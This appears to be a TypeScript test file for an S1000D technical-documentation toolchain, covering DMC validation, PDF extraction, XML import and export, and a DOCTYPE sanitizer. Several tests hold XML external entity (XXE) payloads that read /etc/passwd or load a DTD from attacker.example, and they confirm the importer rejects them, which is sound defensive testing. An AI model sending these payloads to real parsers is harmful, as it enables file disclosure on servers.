import assert from 'node:assert/strict';
import test from 'node:test';
import JSZip from 'jszip';
import { classifyExtractedBlocks } from './classifier';
import { formatDmc, validateDmc } from './dmc';
import { buildPublicationExportZip } from './exportArchive';
import { extractDigitalPdf, generateImageOnlyTestPdf, generateSampleTechnicalPdf } from './pdfExtractor';
import { generateS1000dPublicationPdf } from './pdfPublisher';
import { createSeedDataModules, createSeedProject, DEFAULT_EMPTY_RESOURCES } from './sampleData';
import { extractBrexRulesFromXml, validateS1000dDocument } from './validator';
import { computeXmlDiff } from './xmlDiff';
import { generateDataModuleFromClassifiedBlocks, parseS1000dXml, serializeS1000dXml } from './xmlEngine';
import {
  buildDataModuleFromXmlImport,
  inspectXmlImportCandidate,
  SAMPLE_IMPORTABLE_S1000D_XML,
} from './xmlImporter';

test('DMC formatting and strict validation catches missing and invalid fields without inventing values', () => {
  const validDmc = {
    modelIdentCode: 'AEROX7',
    systemDiffCode: 'A',
    systemCode: '29',
    subSystemCode: '1',
    subSubSystemCode: '1',
    assyCode: '00',
    disassyCode: '00',
    disassyCodeVariant: 'A',
    infoCode: '520',
    infoCodeVariant: 'A',
    itemLocationCode: 'A',
  };
  assert.equal(formatDmc(validDmc), 'DMC-AEROX7-A-29-11-00-00A-520A-A');
  assert.equal(validateDmc(validDmc).length, 0);

  const missingDmc = { ...validDmc, modelIdentCode: '', systemCode: 'X' };
  const issues = validateDmc(missingDmc);
  assert.equal(issues.length, 2);
  assert.equal(issues[0].code, 'DMC_MISSING_MODELIDENTCODE');
  assert.equal(issues[1].code, 'DMC_FORMAT_SYSTEMCODE');
});

test('Digital PDF extraction extracts multi-page blocks, measurements, and repeated headers/footers', async () => {
  const pdfBytes = await generateSampleTechnicalPdf();
  const { report, blocks } = await extractDigitalPdf(pdfBytes, 'sample-actuator.pdf');

  assert.equal(report.pageCount, 2);
  assert.equal(report.ocrRequired, false);
  assert.ok(blocks.length >= 10);
  assert.ok(blocks.some((b) => b.rawCategory === 'warning' && b.originalText.includes('Depressurize')));
  assert.ok(blocks.some((b) => b.rawCategory === 'caution' && b.originalText.includes('Cap all open')));
  assert.ok(blocks.some((b) => b.measurements.includes('3000 psi')));
  assert.ok(blocks.some((b) => b.isHeaderOrFooter));
});

test('Image-only PDF detection flags ocrRequired instead of silently producing empty output', async () => {
  const imagePdf = await generateImageOnlyTestPdf();
  const { report, blocks } = await extractDigitalPdf(imagePdf, 'scanned.pdf');

  assert.equal(report.pageCount, 1);
  assert.equal(report.ocrRequired, true);
  assert.ok(report.ocrWarning && report.ocrWarning.includes('OCR'));
  assert.equal(blocks.length, 0);
});

test('Content classification distinguishes procedural steps from numbered specifications and flags ambiguous blocks', async () => {
  const pdfBytes = await generateSampleTechnicalPdf();
  const { blocks } = await extractDigitalPdf(pdfBytes, 'sample-actuator.pdf');
  const { classifications, recommendedDmType } = classifyExtractedBlocks(blocks);

  assert.equal(recommendedDmType, 'procedural');
  const warningCls = classifications.find((c) => {
    const b = blocks.find((x) => x.id === c.blockId);
    return b?.originalText.startsWith('WARNING:');
  });
  assert.equal(warningCls?.category, 'warning');

  const specCls = classifications.find((c) => {
    const b = blocks.find((x) => x.id === c.blockId);
    return b?.originalText.includes('Rated operating pressure');
  });
  assert.equal(specCls?.category, 'technical_spec');

  // Ambiguous numbered paragraph without verb or spec keyword triggers needsReview
  const ambiguous = classifyExtractedBlocks([
    {
      id: 'amb-1',
      pageNumber: 1,
      readingOrder: 1,
      bbox: { x: 10, y: 10, width: 100, height: 15 },
      originalText: '4. Legacy reference item pending bulletin update.',
      rawCategory: 'procedure',
      confidence: 0.7,
      isHeaderOrFooter: false,
      measurements: [],
    },
  ]);
  assert.equal(ambiguous.needsReviewCount, 1);
  assert.equal(ambiguous.classifications[0].category, 'needs_review');
});

test('Bidirectional XML <-> NormalizedDocumentModel synchronization preserves unsupported XML and rejects XXE', () => {
  const project = createSeedProject();
  const [descDm] = createSeedDataModules(project);

  // Inject an unsupported valid S1000D Issue 4.2 element (<applicCrossRefTableRef> or <symbol>)
  const customXml = descDm.xmlContent.replace(
    '</description>',
    '      <commonInfo><para id="ci-1">Preserved commonInfo block</para></commonInfo>\n    </description>'
  );

  const parsed = parseS1000dXml(customXml);
  assert.equal(parsed.ok, true);
  assert.ok(parsed.model);
  assert.ok(parsed.model.blocks.some((b) => b.type === 'unsupportedXml' && b.tagName === 'commonInfo'));

  // Edit visual title -> serialize back to XML -> verify title updated AND commonInfo preserved verbatim
  parsed.model.techName = 'Updated Hydraulic Actuator Assembly';
  const reserialized = serializeS1000dXml(parsed.model);
  assert.ok(reserialized.includes('<techName>Updated Hydraulic Actuator Assembly</techName>'));
  assert.ok(reserialized.includes('<commonInfo><para id="ci-1">Preserved commonInfo block</para></commonInfo>'));

  // Malformed XML returns error cleanly without crashing
  const malformed = parseS1000dXml('<dmodule><identAndStatusSection></dmodule>');
  assert.equal(malformed.ok, false);
  assert.ok(malformed.error);

  // XXE protection rejects DOCTYPE/ENTITY
  const xxe = parseS1000dXml('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><dmodule/>');
  assert.equal(xxe.ok, false);
  assert.ok(xxe.error?.message.includes('XXE'));
});

test('5-Layer validation keeps PENDING when official XSD/BREX are absent and executes real XPath BREX rules when loaded', () => {
  const project = createSeedProject();
  const [descDm] = createSeedDataModules(project);

  // Without official XSD/BREX loaded -> NEVER returns PASS (stays PENDING)
  const pendingVal = validateS1000dDocument({
    xmlContent: descDm.xmlContent,
    resources: DEFAULT_EMPTY_RESOURCES,
  });
  assert.equal(pendingVal.overallStatus, 'PENDING');
  assert.equal(pendingVal.layers.schema, 'PENDING');
  assert.equal(pendingVal.layers.brex, 'PENDING');

  // With official XSD + real BREX XML loaded -> executes real XPath rules!
  const sampleBrex = `<?xml version="1.0" encoding="UTF-8"?>
  <dmodule>
    <content>
      <brex>
        <contextRules>
          <structureObjectRuleGroup>
            <structureObjectRule id="BR-01">
              <objectPath allowedObjectFlag="0">//para[contains(., 'FORBIDDEN_PHRASE')]</objectPath>
              <objectUse>Prohibit FORBIDDEN_PHRASE in paragraph text</objectUse>
            </structureObjectRule>
            <structureObjectRule id="BR-02">
              <objectPath allowedObjectFlag="2">//dmStatus/originator</objectPath>
              <objectUse>Originator element is mandatory</objectUse>
            </structureObjectRule>
          </structureObjectRuleGroup>
        </contextRules>
      </brex>
    </content>
  </dmodule>`;

  assert.equal(extractBrexRulesFromXml(sampleBrex).rules.length, 2);

  const xmlWithViolation = descDm.xmlContent.replace('3000 psi', 'FORBIDDEN_PHRASE 3000 psi');
  const failVal = validateS1000dDocument({
    xmlContent: xmlWithViolation,
    resources: {
      officialSchemas: { 'descript.xsd': '<xs:schema/>' },
      officialBrexXml: sampleBrex,
      officialBrexName: 'Generic-4.2-BREX.xml',
      projectBrexXml: null,
      approvedStylesheetName: null,
    },
  });
  assert.equal(failVal.overallStatus, 'FAIL');
  assert.equal(failVal.layers.brex, 'FAIL');
  assert.ok(failVal.findings.some((f) => f.errorCode === 'BREX_PROHIBITED_BR-01'));

  // Broken internalRef fails reference layer
  const brokenRefXml = descDm.xmlContent.replace(
    '<para id="par-001">',
    '<para id="par-001"><internalRef internalRefId="non-existent-id">Fig 99</internalRef> '
  );
  const refFail = validateS1000dDocument({
    xmlContent: brokenRefXml,
    resources: DEFAULT_EMPTY_RESOURCES,
  });
  assert.equal(refFail.layers.reference, 'FAIL');
  assert.ok(refFail.findings.some((f) => f.errorCode === 'REF_INTERNAL_BROKEN'));
});

test('End-to-end conversion, live PDF publication, XML diff, and ZIP archive export', async () => {
  const project = createSeedProject();
  const pdfBytes = await generateSampleTechnicalPdf();
  const { blocks } = await extractDigitalPdf(pdfBytes, 'sample-actuator.pdf');
  const { classifications, recommendedDmType } = classifyExtractedBlocks(blocks);

  const generated = generateDataModuleFromClassifiedBlocks({
    project,
    sourceDocumentId: 'doc-test',
    techName: 'Hydraulic Actuator Assembly',
    dmType: recommendedDmType,
    extractedBlocks: blocks,
    classifications,
  });

  assert.ok(generated.xmlContent.includes('<procedure>'));
  assert.ok(generated.traceability.length > 0);

  // Live PDF publication generation
  const pubPdf = await generateS1000dPublicationPdf({ model: generated.model });
  assert.ok(pubPdf.byteLength > 1000);
  // Check PDF magic header %PDF-
  assert.equal(Buffer.from(pubPdf.slice(0, 5)).toString('ascii'), '%PDF-');

  // XML diff detects modifications
  const modifiedXml = generated.xmlContent.replace('Hydraulic Actuator Assembly', 'Main Actuator Assembly');
  const diffRes = computeXmlDiff(generated.xmlContent, modifiedXml);
  assert.equal(diffRes.addedLines, 1);
  assert.equal(diffRes.removedLines, 1);

  // ZIP export archive generation
  const dms = createSeedDataModules(project);
  const pkg = await buildPublicationExportZip({
    project,
    modules: dms,
    resources: DEFAULT_EMPTY_RESOURCES,
  });
  const loadedZip = await JSZip.loadAsync(pkg.zipBytes);
  assert.ok(loadedZip.file('manifest.json'));
  assert.ok(loadedZip.file('reports/validation-report.json'));
  assert.ok(loadedZip.file('reports/review-records.json'));
  assert.ok(loadedZip.file('reports/traceability-report.json'));
  assert.ok(pkg.missingDependencies.length > 0);
});

test('XML file importer inspects S1000D XML, enforces XXE protection, handles duplicates, and supports malformed draft opening', () => {
  const project = createSeedProject();
  const seedDms = createSeedDataModules(project);

  // 1. Valid S1000D XML import
  const validCand = inspectXmlImportCandidate({
    filename: 'DMC-AEROX7-A-29-21-00-00A-720A-A.xml',
    xmlContent: SAMPLE_IMPORTABLE_S1000D_XML,
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(validCand.status, 'ready');
  assert.equal(validCand.dmCode, 'DMC-AEROX7-A-29-21-00-00A-720A-A');
  assert.equal(validCand.dmType, 'procedural');
  assert.equal(validCand.techName, 'Auxiliary Hydraulic Reservoir Module');
  assert.ok(validCand.blockCount >= 5);

  const built = buildDataModuleFromXmlImport({
    candidate: validCand,
    projectId: project.id,
    actorEmail: 'author@aerotech.example',
    existingModules: seedDms,
    duplicateStrategy: 'import_copy',
  });
  assert.equal(built.action, 'create');
  assert.ok(built.record);
  assert.equal(built.record?.validationStatus, 'PENDING');
  assert.equal(built.record?.reviewStatus, 'draft');

  // 2. Duplicate DMC detection + replace vs skip
  const dupCand = inspectXmlImportCandidate({
    filename: 'duplicate.xml',
    xmlContent: seedDms[0].xmlContent,
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(dupCand.status, 'duplicate');
  assert.equal(dupCand.duplicateModuleId, seedDms[0].id);

  const skipped = buildDataModuleFromXmlImport({
    candidate: dupCand,
    projectId: project.id,
    actorEmail: 'author@aerotech.example',
    existingModules: seedDms,
    duplicateStrategy: 'skip',
  });
  assert.equal(skipped.action, 'skip');
  assert.equal(skipped.record, null);

  const replaced = buildDataModuleFromXmlImport({
    candidate: dupCand,
    projectId: project.id,
    actorEmail: 'author@aerotech.example',
    existingModules: seedDms,
    duplicateStrategy: 'replace',
  });
  assert.equal(replaced.action, 'replace');
  assert.equal(replaced.record?.id, seedDms[0].id);
  assert.equal(replaced.record?.currentVersionNumber, seedDms[0].currentVersionNumber + 1);

  // 3. XXE rejection and non-dmodule XML rejection
  const xxeCand = inspectXmlImportCandidate({
    filename: 'xxe.xml',
    xmlContent: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><dmodule/>',
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(xxeCand.status, 'error');
  assert.ok(xxeCand.errorMessage?.includes('XXE'));

  const wrongRootCand = inspectXmlImportCandidate({
    filename: 'other.xml',
    xmlContent: '<?xml version="1.0"?><catalog><item>Test</item></catalog>',
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(wrongRootCand.status, 'error');
  assert.ok(wrongRootCand.errorMessage?.includes('<dmodule>'));

  // 4. Malformed <dmodule> draft opens as malformed_draft with FAIL validation so author can repair in XML Editor
  const brokenDmCand = inspectXmlImportCandidate({
    filename: 'broken-draft.xml',
    xmlContent: '<dmodule><identAndStatusSection><dmTitle><techName>Broken</techName></dmodule>',
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(brokenDmCand.status, 'malformed_draft');
  const builtBroken = buildDataModuleFromXmlImport({
    candidate: brokenDmCand,
    projectId: project.id,
    actorEmail: 'author@aerotech.example',
    existingModules: seedDms,
    duplicateStrategy: 'import_copy',
  });
  assert.equal(builtBroken.action, 'create');
  assert.equal(builtBroken.record?.validationStatus, 'FAIL');
});

test('S1000D DOCTYPE sanitizer safely strips standard dmodule DTD/NOTATION/NDATA prologs while blocking XXE payloads', () => {
  const project = createSeedProject();
  const seedDms = createSeedDataModules(project);

  // 1. Standard S1000D XML with <!DOCTYPE dmodule [ <!NOTATION ...> <!ENTITY ICN-... NDATA cgm> ]>
  const s1000dWithIcnDoctype = SAMPLE_IMPORTABLE_S1000D_XML.replace(
    '<dmodule ',
    `<!DOCTYPE dmodule [
  <!-- Standard CSDB ICN graphic notation and unparsed entities -->
  <!NOTATION cgm PUBLIC "-//USA-DOD//NOTATION Computer Graphics Metafile//EN">
  <!ENTITY ICN-AEROX7-A-292100-A-CAGE1-00001-A-001-01 SYSTEM "ICN-AEROX7-A-292100-A-CAGE1-00001-A-001-01.cgm" NDATA cgm>
]>
<dmodule `
  );
  const icnCand = inspectXmlImportCandidate({
    filename: 'csdb-with-doctype.xml',
    xmlContent: s1000dWithIcnDoctype,
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(icnCand.status, 'ready');
  assert.equal(icnCand.doctypeStripped, true);
  assert.equal(icnCand.xmlContent.includes('<!DOCTYPE'), false);
  assert.ok(icnCand.xmlContent.startsWith('<?xml version="1.0"'));
  assert.equal(icnCand.dmCode, 'DMC-AEROX7-A-29-21-00-00A-720A-A');
  assert.ok(icnCand.blockCount >= 5);

  // 2. Standard S1000D XML with external SYSTEM DTD reference only
  const s1000dWithSystemDtd = SAMPLE_IMPORTABLE_S1000D_XML.replace(
    '<dmodule ',
    '<!DOCTYPE dmodule SYSTEM "http://www.s1000d.org/S1000D_4-2/xml_schema_flat/proced.dtd">\n<dmodule '
  );
  const sysCand = inspectXmlImportCandidate({
    filename: 'system-dtd.xml',
    xmlContent: s1000dWithSystemDtd,
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(sysCand.status, 'ready');
  assert.equal(sysCand.doctypeStripped, true);
  assert.equal(sysCand.xmlContent.includes('<!DOCTYPE'), false);

  // 3. Adversarial XXE: external parsed entity inside <!DOCTYPE dmodule>
  const xxeParsedEntity = SAMPLE_IMPORTABLE_S1000D_XML.replace(
    '<dmodule ',
    '<!DOCTYPE dmodule [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n<dmodule '
  );
  const xxeParsedCand = inspectXmlImportCandidate({
    filename: 'xxe-dmodule.xml',
    xmlContent: xxeParsedEntity,
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(xxeParsedCand.status, 'error');
  assert.ok(xxeParsedCand.errorMessage?.includes('XXE'));

  // 4. Adversarial XXE: quoted "NDATA" inside SYSTEM URI without real NDATA keyword
  const xxeFakeNdata = SAMPLE_IMPORTABLE_S1000D_XML.replace(
    '<dmodule ',
    '<!DOCTYPE dmodule [<!ENTITY xxe SYSTEM "file:///tmp/NDATA/secret.txt">]>\n<dmodule '
  );
  const xxeFakeNdataCand = inspectXmlImportCandidate({
    filename: 'xxe-fake-ndata.xml',
    xmlContent: xxeFakeNdata,
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(xxeFakeNdataCand.status, 'error');
  assert.ok(xxeFakeNdataCand.errorMessage?.includes('XXE'));

  // 5. Adversarial XXE: parameter entity <!ENTITY % ...> inside <!DOCTYPE dmodule>
  const xxeParamEntity = SAMPLE_IMPORTABLE_S1000D_XML.replace(
    '<dmodule ',
    '<!DOCTYPE dmodule [<!ENTITY % pe SYSTEM "http://attacker.example/dtd">]>\n<dmodule '
  );
  const xxeParamCand = inspectXmlImportCandidate({
    filename: 'xxe-param.xml',
    xmlContent: xxeParamEntity,
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(xxeParamCand.status, 'error');
  assert.ok(xxeParamCand.errorMessage?.includes('XXE'));

  // 6. Non-S1000D custom DOCTYPE root
  const customDoctype = SAMPLE_IMPORTABLE_S1000D_XML.replace(
    '<dmodule ',
    '<!DOCTYPE customRoot SYSTEM "evil.dtd">\n<dmodule '
  );
  const customCand = inspectXmlImportCandidate({
    filename: 'custom-doctype.xml',
    xmlContent: customDoctype,
    resources: DEFAULT_EMPTY_RESOURCES,
    existingModules: seedDms,
    projectId: project.id,
  });
  assert.equal(customCand.status, 'error');
  assert.ok(customCand.errorMessage?.includes('XXE'));
});

